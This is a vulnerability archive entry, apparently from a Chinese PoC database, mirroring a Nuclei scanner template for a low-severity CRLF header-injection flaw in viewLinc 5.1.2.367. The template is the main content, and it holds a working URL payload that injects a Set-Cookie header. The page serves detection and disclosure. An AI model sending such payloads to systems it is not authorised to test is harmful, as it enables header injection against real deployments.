---
title: 'viewlinc-crlf-injection: viewLinc 5.1.2.367 - Carriage Return Line Feed Attack'
cve: ''
severity: 低危
type: ''
vendor: ''
product: viewLinc 5.1.2.367
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/viewlinc-crlf-injection.yaml
biupoc_url: https://poc.biu.life/ti/xLRI6snNyyKcbywPIIU6yqlR8DoHf9K5xANadN-bMRMiKG7RdeakoScoPZIo4rX-6DQUp2ILBxAfM9eTFQJagv1S1PszYcJ8FS1Rm8FkrzTomZTnccHkXqnlE7BgPD9XByg
references:
- https://s4e.io/tools/viewlinc-crlf-injection
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/viewlinc-crlf-injection.yaml
- https://github.com/geeknik/the-nuclei-templates/blob/main/viewlinc-crlf-injection.yaml
---

# viewlinc-crlf-injection: viewLinc 5.1.2.367 - Carriage Return Line Feed Attack

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xLRI6snNyyKcbywPIIU6yqlR8DoHf9K5xANadN-bMRMiKG7RdeakoScoPZIo4rX-6DQUp2ILBxAfM9eTFQJagv1S1PszYcJ8FS1Rm8FkrzTomZTnccHkXqnlE7BgPD9XByg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：viewLinc 5.1.2.367
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

viewLinc 5.1.2.367 (and sometimes 5.1.1.50) allows remote attackers to inject a carriage return line feed (CRLF) character into the responses returned by the product, which allows attackers to inject arbitrary HTTP headers into the response returned.

## PoC

```yaml
id: viewlinc-crlf-injection

info:
  name: viewLinc 5.1.2.367 - Carriage Return Line Feed Attack
  author: geeknik
  severity: low
  description: viewLinc 5.1.2.367 (and sometimes 5.1.1.50) allows remote attackers to inject a carriage return line feed (CRLF) character into the responses returned by the product, which allows attackers to inject arbitrary HTTP headers into the response returned.
  reference:
    - https://www.vaisala.com/en/products/systems/indoor-monitoring-systems/viewlinc-continuous-monitoring-system
  metadata:
    max-request: 1
  tags: crlf,viewlinc,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/%0ASet-Cookie:crlfinjection=crlfinjection"

    matchers-condition: or
    matchers:
      - type: word
        words:
          - "Server: viewLinc/5.1.2.367"
          - "Set-Cookie: crlfinjection=crlfinjection"
        part: header
        condition: and

      - type: word
        words:
          - "Server: viewLinc/5.1.1.50"
          - "Set-Cookie: crlfinjection=crlfinjection"
        part: header
        condition: and
# digest: 4b0a00483046022100c9977049d212eef64a8272e362ea974ba1b6df0417e71250f9cfff0e2d2a3451022100dff51ae0400f85b224312e696a156fff1817832289767a1912da0dcf0e529ed9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_viewlinc-crlf-injection-viewlinc-5-1-2-367-carriage-return-line-feed-attack.yaml`](../../pocs/2025/2025_viewlinc-crlf-injection-viewlinc-5-1-2-367-carriage-return-line-feed-attack.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/viewlinc-crlf-injection.yaml
- https://s4e.io/tools/viewlinc-crlf-injection
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/viewlinc-crlf-injection.yaml
- https://github.com/geeknik/the-nuclei-templates/blob/main/viewlinc-crlf-injection.yaml
